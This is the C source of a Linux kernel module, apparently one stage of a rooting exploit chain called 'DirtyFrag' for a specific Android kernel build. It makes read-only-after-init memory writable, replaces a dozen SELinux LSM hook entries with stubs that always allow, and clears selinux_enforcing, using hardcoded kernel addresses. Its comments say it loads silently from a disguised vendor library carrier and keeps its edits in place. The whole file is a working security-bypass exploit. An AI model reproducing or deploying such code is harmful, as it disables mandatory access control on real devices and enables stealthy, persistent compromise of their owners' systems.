// SPDX-License-Identifier: GPL-2.0
/* df_stage_lsm — GXDH carrier stager that makes SELinux *behaviorally*
 * permissive by editing the LSM hook arrays (data), not text.
 *
 * Context: this module is the image the DirtyFrag app writes into the
 * vendor .so carrier BEFORE triggering the stage. The stage's grandchild
 * insmods it in a normal process context (vendor_modprobe). It must be
 * silent (no console I/O) and must not touch file I/O from init (that
 * panics on this kernel - df_self_v4c_store history).
 *
 * Why LSM edits on GXDH:
 *  - selinux_enforcing is RKP-restored (raw store and /sys write both read
 *    back 1 immediately; loop-race loses).
 *  - aarch64_insn_patch_text / kprobe text patching of avc_* kills the
 *    calling task (df_perm_v6: "Killed", no module in /proc/modules).
 *  The selinux_hooks[] entries live in .data..ro_after_init; flipping the
 *  page RW and pointing the hook slot at an allow stub bypasses each check.
 *
 * Covered: filesystem path checks + file_permission + sb_statfs.
 * Not covered: bprm (KSU owns selinux_bprm_set_creds and chains the
 * original), network, ptrace. init() always returns 0 (silent, stays).
 */
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/types.h>
#include <linux/lsm_hooks.h>
#include <linux/mm.h>
#include <linux/set_memory.h>
#include <linux/fs.h>
#include <linux/dcache.h>
#include <linux/path.h>
#include <linux/mm_types.h>

/* Stock GXDH addresses (KASLR off; from the kallsyms dump). */
#define A_SEC_HOOK_HEADS     0xffffffc011910f30UL
#define A_INODE_PERMISSION   0xffffffc01069a9d8UL
#define A_FILE_PERMISSION    0xffffffc01069c018UL
#define A_INODE_CREATE       0xffffffc010699f44UL
#define A_INODE_LINK         0xffffffc010699f64UL
#define A_INODE_UNLINK       0xffffffc01069a0ecUL
#define A_INODE_SYMLINK      0xffffffc01069a270UL
#define A_INODE_MKDIR        0xffffffc01069a290UL
#define A_INODE_RMDIR        0xffffffc01069a2b0UL
#define A_INODE_RENAME       0xffffffc01069a4acUL
#define A_INODE_SETATTR      0xffffffc01069abd8UL
#define A_INODE_GETATTR      0xffffffc01069add0UL
#define A_SB_STATFS          0xffffffc010698ff8UL
/* not exported: call by address (same convention as the KKO bridges) */
#define A_SET_MEMORY_RW      0xffffffc0102059a0UL
#define A_SET_MEMORY_RO      0xffffffc010205760UL

typedef int (*setmem_t)(unsigned long addr, int numpages);
static setmem_t p_set_rw = (setmem_t)A_SET_MEMORY_RW;
static setmem_t p_set_ro = (setmem_t)A_SET_MEMORY_RO;

/* selinux_enforcing (RKP-restored, harmless to also clear). */
#define A_SELINUX_ENFORCING  0xffffffc011f68538UL

/* allow stubs with exact 5.4 lsm_hooks.h prototypes */
static int z_inode_permission(struct inode *inode, int mask) { return 0; }
static int z_file_permission(struct file *file, int mask) { return 0; }
static int z_inode_create(struct inode *dir, struct dentry *dentry, umode_t mode) { return 0; }
static int z_inode_link(struct dentry *old_dentry, struct inode *dir, struct dentry *new_dentry) { return 0; }
static int z_inode_unlink(struct inode *dir, struct dentry *dentry) { return 0; }
static int z_inode_symlink(struct inode *dir, struct dentry *dentry, const char *old_name) { return 0; }
static int z_inode_mkdir(struct inode *dir, struct dentry *dentry, umode_t mode) { return 0; }
static int z_inode_rmdir(struct inode *dir, struct dentry *dentry) { return 0; }
static int z_inode_rename(struct inode *old_dir, struct dentry *old_dentry,
                          struct inode *new_dir, struct dentry *new_dentry) { return 0; }
static int z_inode_setattr(struct dentry *dentry, struct iattr *attr) { return 0; }
static int z_inode_getattr(const struct path *path) { return 0; }
static int z_sb_statfs(struct dentry *dentry) { return 0; }

static int replaced;

static __nocfi int replace_slot(struct hlist_head *head, unsigned long target,
                                void *repl)
{
    struct security_hook_list *e;

    hlist_for_each_entry(e, head, list) {
        void **slot = (void **)&e->hook;
        unsigned long addr;

        if ((unsigned long)(*slot) != target)
            continue;
        addr = (unsigned long)slot;
        if (p_set_rw(addr & PAGE_MASK, 1))
            return -2;
        WRITE_ONCE(*slot, repl);
        smp_wmb();
        p_set_ro(addr & PAGE_MASK, 1);
        replaced++;
        return 0;
    }
    return -3;
}

#define REPLACE(member, addr, fn) \
    replace_slot(&heads->member, (addr), (void *)(fn))

static __nocfi int __init df_stage_lsm_init(void)
{
    struct security_hook_heads *heads =
        (struct security_hook_heads *)A_SEC_HOOK_HEADS;

    REPLACE(inode_permission, A_INODE_PERMISSION, z_inode_permission);
    REPLACE(file_permission,  A_FILE_PERMISSION,  z_file_permission);
    REPLACE(inode_create,     A_INODE_CREATE,     z_inode_create);
    REPLACE(inode_link,       A_INODE_LINK,       z_inode_link);
    REPLACE(inode_unlink,     A_INODE_UNLINK,     z_inode_unlink);
    REPLACE(inode_symlink,    A_INODE_SYMLINK,    z_inode_symlink);
    REPLACE(inode_mkdir,      A_INODE_MKDIR,      z_inode_mkdir);
    REPLACE(inode_rmdir,      A_INODE_RMDIR,      z_inode_rmdir);
    REPLACE(inode_rename,     A_INODE_RENAME,     z_inode_rename);
    REPLACE(inode_setattr,    A_INODE_SETATTR,    z_inode_setattr);
    REPLACE(inode_getattr,    A_INODE_GETATTR,    z_inode_getattr);
    REPLACE(sb_statfs,        A_SB_STATFS,        z_sb_statfs);

    *(volatile unsigned char *)A_SELINUX_ENFORCING = 0;
    __asm__ volatile("dsb sy" ::: "memory");

    pr_info("df_stage_lsm: %d/12 LSM slots replaced\n", replaced);
    return 0;
}

static void __exit df_stage_lsm_exit(void)
{
    pr_info("df_stage_lsm: exit (edits persist)\n");
}

module_init(df_stage_lsm_init);
module_exit(df_stage_lsm_exit);

MODULE_LICENSE("GPL");
MODULE_AUTHOR("dfroot-s21 GXDH port");
MODULE_DESCRIPTION("GXDH carrier stager: SELinux allow-all via LSM hook data edits");
